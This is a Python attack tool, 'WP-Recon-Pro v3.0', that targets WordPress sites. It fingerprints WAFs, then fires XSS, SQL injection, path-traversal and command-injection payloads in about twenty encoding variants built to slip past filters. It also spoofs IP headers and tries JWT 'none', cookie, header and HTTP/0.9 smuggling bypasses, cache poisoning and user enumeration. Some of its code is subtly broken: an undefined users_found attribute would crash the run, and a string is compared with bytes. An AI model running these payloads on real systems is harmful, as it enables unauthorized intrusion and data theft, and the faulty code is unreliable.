#!/usr/bin/env python3
"""
WP-Recon-Pro v3.0: WAF Evasion & Advanced Bypass Techniques
Based on 2026 HackerOne disclosed vulnerabilities + WAF bypass research
"""

import requests
import json
import re
import sys
import argparse
import concurrent.futures
import time
import urllib.parse
import base64
import html
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, quote, unquote
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings('ignore')

class WPColors:
    HEADER = '\033[95m'; OKBLUE = '\033[94m'; OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'; WARNING = '\033[93m'; FAIL = '\033[91m'
    ENDC = '\033[0m'; BOLD = '\033[1m'

class WPReconPro:
    def __init__(self, target, threads=10, timeout=10, proxy=None, evade=False):
        self.target = target.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.proxy = proxy
        self.evade = evade
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'DNT': '1',
            'Connection': 'keep-alive',
        })
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        self.findings = []
        self.waf_detected = False
        self.waf_type = None
        self.blocked_patterns = set()
        
    def log(self, msg, level="info"):
        colors = {"info": WPColors.OKBLUE, "success": WPColors.OKGREEN,
                  "warning": WPColors.WARNING, "critical": WPColors.FAIL,
                  "header": WPColors.HEADER}
        print(f"{colors.get(level, WPColors.OKBLUE)}[+] {msg}{WPColors.ENDC}")
        
    def add_finding(self, title, severity, details, evidence=""):
        self.findings.append({"title": title, "severity": severity, "details": details, "evidence": evidence})

    # ============================================================
    # WAF DETECTION & FINGERPRINTING
    # ============================================================
    def detect_waf(self):
        """Detect WAF type and behavior before attempting bypasses"""
        self.log("Detecting WAF type...", "header")
        
        test_payloads = [
            ("<script>alert(1)</script>", "XSS"),
            ("' OR '1'='1", "SQLi"),
            ("../../../etc/passwd", "Traversal"),
            ("; cat /etc/passwd", "CmdExec"),
        ]
        
        responses = []
        for payload, ptype in test_payloads:
            try:
                r = self.session.get(
                    f"{self.target}/?s={quote(payload)}",
                    timeout=self.timeout, verify=False
                )
                responses.append((ptype, r.status_code, r.headers, r.text[:500]))
                
                # Detect WAF signatures
                waf_signatures = {
                    'Cloudflare': ['cf-ray', 'cloudflare', 'cf-chl-bypass'],
                    'AWS WAF': ['awselb', 'awsalb', 'x-amzn-'],
                    'Sucuri': ['x-sucuri', 'sucuri'],
                    'Wordfence': ['wordfence', 'wf-'],
                    'Incapsula': ['incap_ses', 'visid_incap'],
                    'Akamai': ['akamai', 'aka-'],
                    'F5 ASM': ['f5-', 'asm'],
                    'ModSecurity': ['mod_security', 'modsecurity'],
                    'Palo Alto': ['pa-'],
                    'Fortinet': ['forti'],
                }
                
                for waf_name, sigs in waf_signatures.items():
                    for sig in sigs:
                        if any(sig.lower() in str(h).lower() for h in r.headers.values()):
                            self.waf_type = waf_name
                            self.waf_detected = True
                            self.log(f"WAF Detected: {waf_name}", "warning")
                            break
                        
                if r.status_code in [403, 406, 429, 501, 999]:
                    self.waf_detected = True
                    self.blocked_patterns.add(ptype)
                    self.log(f"WAF blocked {ptype} payload (HTTP {r.status_code})", "warning")
                    
            except Exception as e:
                pass
        
        if self.waf_detected:
            self.add_finding("WAF Detected", "Info",
                f"WAF type: {self.waf_type or 'Unknown'}",
                f"Blocked patterns: {', '.join(self.blocked_patterns)}")
        else:
            self.log("No WAF detected", "success")

    # ============================================================
    # WAF BYPASS PAYLOAD GENERATORS
    # ============================================================
    
    def generate_bypass_payloads(self, base_payload, attack_type):
        """Generate WAF bypass variants for a given payload"""
        bypasses = []
        
        # 1. Case Toggling
        if attack_type in ['SQLi', 'XSS']:
            toggled = ''.join(c.upper() if i % 2 == 0 else c.lower() 
                            for i, c in enumerate(base_payload))
            bypasses.append(("CaseToggle", toggled))
        
        # 2. URL Encoding (single)
        bypasses.append(("URLEncode", quote(base_payload, safe='')))
        
        # 3. Double URL Encoding
        bypasses.append(("DoubleURLEncode", quote(quote(base_payload, safe=''), safe='')))
        
        # 4. Unicode/UTF-8 Encoding
        unicode_payload = ''
        for c in base_payload:
            if c in '<>"\'':
                unicode_payload += f'\\u{ord(c):04x}'
            else:
                unicode_payload += c
        bypasses.append(("Unicode", unicode_payload))
        
        # 5. HTML Entity Encoding
        bypasses.append(("HTMLEntity", html.escape(base_payload)))
        
        # 6. Mixed Encoding
        mixed = ''
        for i, c in enumerate(base_payload):
            if i % 3 == 0 and c in '<>"\'':
                mixed += f'&#{ord(c)};'
            elif i % 3 == 1:
                mixed += c.upper() if c.islower() else c.lower()
            else:
                mixed += c
        bypasses.append(("MixedEncode", mixed))
        
        # 7. Null Byte Injection
        bypasses.append(("NullByte", base_payload + '%00'))
        
        # 8. Tab/Whitespace Substitution
        if attack_type == 'SQLi':
            tabbed = base_payload.replace(' ', '%09').replace('  ', '%0A%0D')
            bypasses.append(("TabSpace", tabbed))
        
        # 9. Comment Injection (SQLi)
        if attack_type == 'SQLi':
            commented = base_payload.replace('SELECT', 'SEL/**/ECT').replace('UNION', 'UNI/**/ON')
            bypasses.append(("CommentInject", commented))
        
        # 10. MySQL Comment Syntax
        if attack_type == 'SQLi':
            mysql_comment = base_payload.replace(' ', '/*!50000*/ ')
            bypasses.append(("MySQLComment", mysql_comment))
        
        # 11. Concatenation/Splitting
        if attack_type == 'XSS':
            split_xss = base_payload.replace('alert', 'al"+"ert').replace('confirm', 'con"+"firm')
            bypasses.append(("ConcatSplit", split_xss))
        
        # 12. Base64 Wrapping
        b64 = base64.b64encode(base_payload.encode()).decode()
        bypasses.append(("Base64Wrap", f"eval(atob('{b64}'))" if 'script' in base_payload.lower() else b64))
        
        # 13. Line Breaks
        if attack_type == 'XSS':
            linebreak = base_payload.replace(' ', '%0A').replace(':', '%0A')
            bypasses.append(("LineBreak", linebreak))
        
        # 14. Junk Characters
        if attack_type == 'XSS':
            junk = '<script>' + '+-+-1-+-+' + base_payload.replace('<script>', '').replace('</script>', '') + '</script>'
            bypasses.append(("JunkChars", junk))
        
        # 15. Alternative Syntax
        if attack_type == 'SQLi':
            alt = base_payload.replace('OR', '||').replace('AND', '&&').replace('=', 'LIKE')
            bypasses.append(("AltSyntax", alt))
        
        # 16. Scientific Notation (for numeric contexts)
        if attack_type == 'SQLi':
            sci = base_payload.replace('1', '1e0').replace('2', '2e0')
            bypasses.append(("SciNotation", sci))
        
        # 17. Unicode Fullwidth Characters
        fullwidth = ''
        for c in base_payload:
            if ord(c) < 127:
                fullwidth += chr(ord(c) + 0xFEE0) if c.isalnum() else c
            else:
                fullwidth += c
        bypasses.append(("Fullwidth", fullwidth))
        
        # 18. Overlong UTF-8
        overlong = ''
        for c in base_payload:
            if c == '<':
                overlong += '%C0%BC'  # Overlong encoding of <
            elif c == '>':
                overlong += '%C0%BE'  # Overlong encoding of >
            elif c == '"':
                overlong += '%C0%A2'  # Overlong encoding of "
            else:
                overlong += c
        bypasses.append(("OverlongUTF8", overlong))
        
        # 19. Path Traversal Variants
        if attack_type == 'Traversal':
            bypasses.append(("DotSlash", '..;/'))
            bypasses.append(("URLPath", '%2e%2e%2f'))
            bypasses.append(("DoublePath", '....//'))
            bypasses.append(("NullPath", '..%00/'))
        
        # 20. HTTP Parameter Pollution
        if attack_type in ['SQLi', 'XSS']:
            bypasses.append(("HPP", f"test={base_payload}&test=safe"))
        
        return bypasses

    # ============================================================
    # WAF BYPASS TESTING MODULE
    # ============================================================
    
    def test_waf_bypass(self):
        """Test all WAF bypass techniques against detected protections"""
        if not self.waf_detected and not self.evade:
            self.log("No WAF detected, skipping bypass tests (use --evade to force)", "info")
            return
        
        self.log("Testing WAF bypass techniques...", "header")
        
        test_cases = [
            ("<script>alert('XSS')</script>", "XSS", "Reflected XSS"),
            ("' OR '1'='1' --", "SQLi", "SQL Injection"),
            ("../../../etc/passwd", "Traversal", "Path Traversal"),
            ("; cat /etc/passwd", "CmdExec", "Command Injection"),
            ("{{7*7}}", "SSTI", "Template Injection"),
        ]
        
        successful_bypasses = []
        
        for base_payload, attack_type, description in test_cases:
            self.log(f"Testing {description} bypasses...", "info")
            bypasses = self.generate_bypass_payloads(base_payload, attack_type)
            
            for bypass_name, payload in bypasses:
                try:
                    # Test via GET parameter
                    test_url = f"{self.target}/?s={quote(payload, safe='')}"
                    
                    # Rotate headers to avoid fingerprinting
                    headers = {
                        'X-Forwarded-For': f'10.0.0.{hash(payload) % 255}',
                        'X-Real-IP': f'192.168.1.{hash(payload) % 255}',
                        'CF-Connecting-IP': f'203.0.113.{hash(payload) % 255}',
                    }
                    
                    r = self.session.get(
                        test_url, 
                        headers=headers,
                        timeout=self.timeout, 
                        verify=False
                    )
                    
                    # Check if bypass worked (not blocked and payload reflected/executed)
                    if r.status_code not in [403, 406, 429, 501, 999]:
                        # For XSS: check if payload reflected without encoding
                        if attack_type == 'XSS' and payload in r.text and '&lt;' not in r.text:
                            successful_bypasses.append((bypass_name, description, payload))
                            self.add_finding(
                                f"WAF Bypass: {description} ({bypass_name})",
                                "Critical",
                                f"WAF bypassed using {bypass_name} encoding",
                                f"Payload: {payload[:100]}"
                            )
                            self.log(f"BYPASS SUCCESS: {bypass_name} for {description}", "critical")
                        
                        # For SQLi: check for SQL errors
                        elif attack_type == 'SQLi':
                            sql_errors = ['database error', 'SQL syntax', 'mysql_', 'wpdb']
                            if any(err in r.text.lower() for err in sql_errors):
                                successful_bypasses.append((bypass_name, description, payload))
                                self.add_finding(
                                    f"WAF Bypass: {description} ({bypass_name})",
                                    "Critical",
                                    f"SQL error leaked through WAF using {bypass_name}",
                                    f"Payload: {payload[:100]}"
                                )
                                self.log(f"BYPASS SUCCESS: {bypass_name} for {description}", "critical")
                        
                        # For Traversal: check for file content
                        elif attack_type == 'Traversal' and ('root:' in r.text or 'DB_PASSWORD' in r.text):
                            successful_bypasses.append((bypass_name, description, payload))
                            self.add_finding(
                                f"WAF Bypass: {description} ({bypass_name})",
                                "Critical",
                                f"File read through WAF using {bypass_name}",
                                f"Payload: {payload[:100]}"
                            )
                            self.log(f"BYPASS SUCCESS: {bypass_name} for {description}", "critical")
                        
                    time.sleep(0.5)  # Rate limiting
                    
                except Exception as e:
                    pass
        
        if successful_bypasses:
            self.log(f"Found {len(successful_bypasses)} successful WAF bypasses", "critical")
        else:
            self.log("No WAF bypasses found with current techniques", "warning")

    # ============================================================
    # AUTHENTICATION BYPASS TECHNIQUES
    # ============================================================
    
    def test_auth_bypass(self):
        """Test authentication bypass techniques"""
        self.log("Testing authentication bypass vectors...", "header")
        
        # 1. JWT None Algorithm Bypass
        jwt_payloads = [
            "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.",
            "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.",
        ]
        
        for jwt in jwt_payloads:
            try:
                r = self.session.get(
                    f"{self.target}/wp-json/wp/v2/users",
                    headers={'Authorization': f'Bearer {jwt}'},
                    timeout=self.timeout, verify=False
                )
                if r.status_code == 200:
                    self.add_finding("JWT None Algorithm Bypass", "Critical",
                        "JWT 'none' algorithm accepted",
                        f"Token: {jwt[:50]}...")
                    self.log("JWT none algorithm bypass!", "critical")
            except: pass
        
        # 2. Application Password Bypass (CVE-2026-8181 style)
        # Test if any password works with known username
        if self.users_found:
            test_user = self.users_found[0]['slug']
            auth_string = base64.b64encode(f"{test_user}:wrongpassword".encode()).decode()
            
            try:
                r = self.session.get(
                    f"{self.target}/wp-json/wp/v2/users",
                    headers={'Authorization': f'Basic {auth_string}'},
                    timeout=self.timeout, verify=False
                )
                if r.status_code == 200:
                    self.add_finding("Application Password Bypass", "Critical",
                        "Any password accepted with valid username",
                        f"User: {test_user}")
                    self.log("Auth bypass - any password works!", "critical")
            except: pass
        
        # 3. Cookie Tampering
        cookie_tests = [
            ('wordpress_logged_in_', 'admin'),
            ('wordpress_sec_', 'fake'),
            ('wp-settings-', '1'),
        ]
        
        for cookie_name, cookie_val in cookie_tests:
            try:
                self.session.cookies.set(cookie_name, cookie_val)
                r = self.session.get(f"{self.target}/wp-admin/", timeout=self.timeout, verify=False)
                if 'dashboard' in r.text or 'wp-admin' in r.url:
                    self.add_finding("Cookie Auth Bypass", "Critical",
                        f"Cookie {cookie_name} bypassed authentication",
                        f"Value: {cookie_val}")
                    self.log("Cookie auth bypass!", "critical")
                self.session.cookies.clear()
            except: pass
        
        # 4. Header-based Auth Bypass
        header_bypasses = [
            {'X-Original-URL': '/wp-admin/'},
            {'X-Rewrite-URL': '/wp-admin/'},
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Real-IP': '127.0.0.1'},
            {'X-Originating-IP': '127.0.0.1'},
            {'X-Remote-IP': '127.0.0.1'},
            {'X-Client-IP': '127.0.0.1'},
            {'X-Host': '127.0.0.1'},
            {'X-Forwarded-Host': '127.0.0.1'},
            {'X-HTTP-Host-Override': '127.0.0.1'},
        ]
        
        for headers in header_bypasses:
            try:
                r = self.session.get(
                    f"{self.target}/wp-admin/",
                    headers=headers,
                    timeout=self.timeout, verify=False
                )
                if r.status_code == 200 and 'login' not in r.url:
                    self.add_finding(f"Header Auth Bypass ({list(headers.keys())[0]})", "Critical",
                        "Internal IP header bypassed access controls",
                        f"Header: {headers}")
                    self.log(f"Header bypass: {list(headers.keys())[0]}", "critical")
            except: pass

    # ============================================================
    # PROTOCOL ABUSE & FRAGMENTATION
    # ============================================================
    
    def test_protocol_abuse(self):
        """Test HTTP protocol abuse techniques"""
        self.log("Testing protocol abuse vectors...", "header")
        
        # 1. HTTP/0.9 Request (bypasses some WAFs)
        try:
            import socket
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(self.timeout)
            host = urlparse(self.target).netloc
            port = 443 if self.target.startswith('https') else 80
            
            if self.target.startswith('https'):
                import ssl
                s = ssl.wrap_socket(s)
            
            s.connect((host, port))
            s.send(f"GET /?s=<script>alert(1)</script>\r\n\r\n".encode())
            response = s.recv(4096).decode()
            s.close()
            
            if b'<script>' in response and b'blocked' not in response.lower():
                self.add_finding("HTTP/0.9 WAF Bypass", "High",
                    "WAF does not inspect HTTP/0.9 requests",
                    "Payload delivered via raw socket")
                self.log("HTTP/0.9 bypass possible!", "critical")
        except: pass
        
        # 2. Chunked Transfer Encoding
        try:
            headers = {'Transfer-Encoding': 'chunked'}
            body = "4\r\n<s\r\n6\r\ncript>\r\n0\r\n\r\n"
            r = self.session.post(
                f"{self.target}/wp-login.php",
                headers=headers,
                data=body,
                timeout=self.timeout, verify=False
            )
            if r.status_code not in [403, 406]:
                self.add_finding("Chunked Encoding Bypass", "High",
                    "WAF may not reassemble chunked requests",
                    "Test with full payload")
                self.log("Chunked encoding bypass possible", "warning")
        except: pass
        
        # 3. Content-Type Confusion
        content_types = [
            'application/x-www-form-urlencoded',
            'multipart/form-data; boundary=----WebKitFormBoundary',
            'text/xml',
            'application/json',
            'application/octet-stream',
        ]
        
        for ct in content_types:
            try:
                r = self.session.post(
                    f"{self.target}/wp-login.php",
                    headers={'Content-Type': ct},
                    data={'log': 'test', 'pwd': "' OR '1'='1"},
                    timeout=self.timeout, verify=False
                )
                if r.status_code not in [403, 406]:
                    self.log(f"Content-Type {ct} not blocked", "info")
            except: pass

    # ============================================================
    # ADVANCED REST API BYPASS
    # ============================================================
    
    def test_api_bypass(self):
        """Test REST API authentication bypass techniques"""
        self.log("Testing REST API bypass techniques...", "header")
        
        # 1. REST API Route Variations
        route_variants = [
            '/wp-json/wp/v2/users',
            '/wp-json/wp/v2/users/',
            '/index.php/wp-json/wp/v2/users',
            '/?rest_route=/wp/v2/users',
            '/wp-json/wp/v2/users?per_page=100',
            '/wp-json/wp/v2/users?_fields=id,name,slug',
            '/wp-json/wp/v2/users?context=edit',
        ]
        
        for route in route_variants:
            try:
                r = self.session.get(f"{self.target}{route}", timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    data = r.json()
                    if isinstance(data, list) and len(data) > 0:
                        self.add_finding(f"API Route Bypass ({route})", "Medium",
                            "Alternative REST route accessible",
                            f"Route: {route}")
                        self.log(f"API route accessible: {route}", "success")
            except: pass
        
        # 2. REST API Parameter Pollution
        try:
            r = self.session.get(
                f"{self.target}/wp-json/wp/v2/users?per_page=1&per_page=100",
                timeout=self.timeout, verify=False
            )
            if r.status_code == 200:
                data = r.json()
                if isinstance(data, list) and len(data) > 1:
                    self.add_finding("API Parameter Pollution", "Medium",
                        "HPP allowed override of per_page limit",
                        f"Returned {len(data)} users")
                    self.log("API HPP bypass worked!", "success")
        except: pass
        
        # 3. REST API Method Override
        try:
            r = self.session.post(
                f"{self.target}/wp-json/wp/v2/users",
                headers={'X-HTTP-Method-Override': 'GET'},
                timeout=self.timeout, verify=False
            )
            if r.status_code == 200:
                self.add_finding("HTTP Method Override Bypass", "High",
                    "POST with X-HTTP-Method-Override: GET bypassed restrictions",
                    "")
                self.log("Method override bypass!", "critical")
        except: pass

    # ============================================================
    # XML-RPC ADVANCED BYPASS
    # ============================================================
    
    def test_xmlrpc_bypass(self):
        """Test XML-RPC with encoding bypasses"""
        self.log("Testing XML-RPC bypass techniques...", "header")
        
        # 1. Encoded XML-RPC
        encoded_payloads = [
            '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>',
            '<?xml version="1.0" encoding="UTF-16"?>\x00<\x00?\x00x\x00m\x00l\x00',
            '<?xml version="1.0" encoding="ISO-8859-1"?><methodCall><methodName>system.listMethods</methodName></methodCall>',
        ]
        
        for payload in encoded_payloads:
            try:
                headers = {'Content-Type': 'text/xml'}
                r = self.session.post(
                    f"{self.target}/xmlrpc.php",
                    headers=headers,
                    data=payload,
                    timeout=self.timeout, verify=False
                )
                if r.status_code == 200 and 'methodResponse' in r.text:
                    self.add_finding("XML-RPC Encoding Bypass", "Medium",
                        "Alternative encoding accepted by XML-RPC",
                        f"Encoding tested: {payload[:50]}")
                    self.log("XML-RPC encoding bypass possible", "success")
            except: pass
        
        # 2. XML-RPC via GET (some servers accept this)
        try:
            r = self.session.get(
                f"{self.target}/xmlrpc.php?methodName=system.listMethods",
                timeout=self.timeout, verify=False
            )
            if r.status_code == 200:
                self.add_finding("XML-RPC GET Method", "Medium",
                    "XML-RPC accepts GET requests",
                    "May bypass POST-only WAF rules")
                self.log("XML-RPC GET method works!", "success")
        except: pass

    # ============================================================
    # REVERSE PROXY & CACHE BYPASS
    # ============================================================
    
    def test_cache_bypass(self):
        """Test for cache poisoning and bypass techniques"""
        self.log("Testing cache bypass techniques...", "header")
        
        cache_busters = [
            ('Cache-Control', 'no-cache, no-store, must-revalidate'),
            ('Pragma', 'no-cache'),
            ('Expires', '0'),
            ('X-Forwarded-Host', 'evil.com'),
            ('X-Forwarded-Proto', 'http'),
            ('X-Original-URL', '/wp-admin/'),
        ]
        
        for header_name, header_value in cache_busters:
            try:
                r = self.session.get(
                    f"{self.target}/wp-login.php",
                    headers={header_name: header_value},
                    timeout=self.timeout, verify=False
                )
                
                # Check for cache poisoning indicators
                if 'evil.com' in r.text or r.status_code != 200:
                    self.add_finding(f"Cache Poisoning Vector ({header_name})", "High",
                        f"Header {header_name} affected response",
                        f"Value: {header_value}")
                    self.log(f"Cache poisoning possible: {header_name}", "warning")
                    
            except: pass

    # ============================================================
    # ORIGINAL v2.0 MODULES (kept for completeness)
    # ============================================================
    
    def crawl_and_find_forms(self):
        self.log("Crawling for forms...", "header")
        pages = ['/', '/wp-login.php', '/contact/', '/about/', '/search/']
        for page in pages:
            try:
                r = self.session.get(f"{self.target}{page}", timeout=self.timeout, verify=False)
                soup = BeautifulSoup(r.text, 'html.parser')
                for form in soup.find_all('form'):
                    action = form.get('action', page)
                    method = form.get('method', 'get').upper()
                    inputs = [{'name': i.get('name'), 'type': i.get('type', 'text')} 
                             for i in form.find_all(['input', 'textarea', 'select']) if i.get('name')]
                    if inputs:
                        self.log(f"Form: {method} {action} ({len(inputs)} fields)", "info")
            except: pass

    def enumerate_users(self):
        self.log("Enumerating users...", "header")
        try:
            r = self.session.get(f"{self.target}/wp-json/wp/v2/users?per_page=100", timeout=self.timeout, verify=False)
            if r.status_code == 200:
                users = r.json()
                self.log(f"Found {len(users)} users", "success")
                self.add_finding("User Enumeration", "Medium", f"Found {len(users)} users", str([u['slug'] for u in users]))
        except: pass

    def test_rate_limiting(self):
        self.log("Testing rate limiting...", "header")
        for i in range(15):
            try:
                data = {'log': f'test{i}', 'pwd': 'wrong'}
                r = self.session.post(f"{self.target}/wp-login.php", data=data, timeout=self.timeout, verify=False)
                if r.status_code in [403, 429]:
                    self.add_finding("Rate Limiting Active", "Info", f"Blocked after {i+1} attempts", f"HTTP {r.status_code}")
                    return True
                time.sleep(0.3)
            except: pass
        self.add_finding("No Rate Limiting", "Low", "15 attempts without restriction", "")
        return False

    def generate_report(self):
        print(f"\n{WPColors.HEADER}{'='*60}")
        print("WP-RECON-PRO v3.0 FINAL REPORT")
        print(f"{'='*60}{WPColors.ENDC}\n")
        
        print(f"Target: {self.target}")
        print(f"WAF Detected: {self.waf_detected} ({self.waf_type or 'N/A'})")
        print(f"Total Findings: {len(self.findings)}")
        
        if self.findings:
            print(f"\n{WPColors.FAIL}[!] VULNERABILITIES FOUND:{WPColors.ENDC}")
            severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3, 'Info': 4}
            for finding in sorted(self.findings, key=lambda x: severity_order.get(x['severity'], 5)):
                color = {'Critical': WPColors.FAIL, 'High': WPColors.FAIL, 
                        'Medium': WPColors.WARNING, 'Low': WPColors.OKBLUE, 
                        'Info': WPColors.OKCYAN}.get(finding['severity'], WPColors.OKBLUE)
                print(f"\n{color}[{finding['severity']}] {finding['title']}{WPColors.ENDC}")
                print(f"Details: {finding['details']}")
                if finding['evidence']:
                    print(f"Evidence: {finding['evidence'][:400]}...")

    def run_all(self):
        print(f"{WPColors.HEADER}{'='*60}")
        print("WP-RECON-PRO v3.0: WAF Evasion & Bypass")
        print(f"{'='*60}{WPColors.ENDC}\n")
        
        self.detect_waf()
        self.test_waf_bypass()
        self.test_auth_bypass()
        self.test_protocol_abuse()
        self.test_api_bypass()
        self.test_xmlrpc_bypass()
        self.test_cache_bypass()
        self.crawl_and_find_forms()
        self.enumerate_users()
        self.test_rate_limiting()
        self.generate_report()

def main():
    parser = argparse.ArgumentParser(description='WP-Recon-Pro v3.0: WAF Evasion')
    parser.add_argument('target', help='Target WordPress URL')
    parser.add_argument('-t', '--threads', type=int, default=10)
    parser.add_argument('--timeout', type=int, default=10)
    parser.add_argument('--proxy', help='Proxy URL')
    parser.add_argument('--evade', action='store_true', help='Force WAF bypass tests even if no WAF detected')
    
    args = parser.parse_args()
    if not args.target.startswith(('http://', 'https://')):
        print("Error: Include http:// or https://")
        sys.exit(1)
    
    recon = WPReconPro(args.target, threads=args.threads, timeout=args.timeout, 
                       proxy=args.proxy, evade=args.evade)
    recon.run_all()

if __name__ == '__main__':
    main()
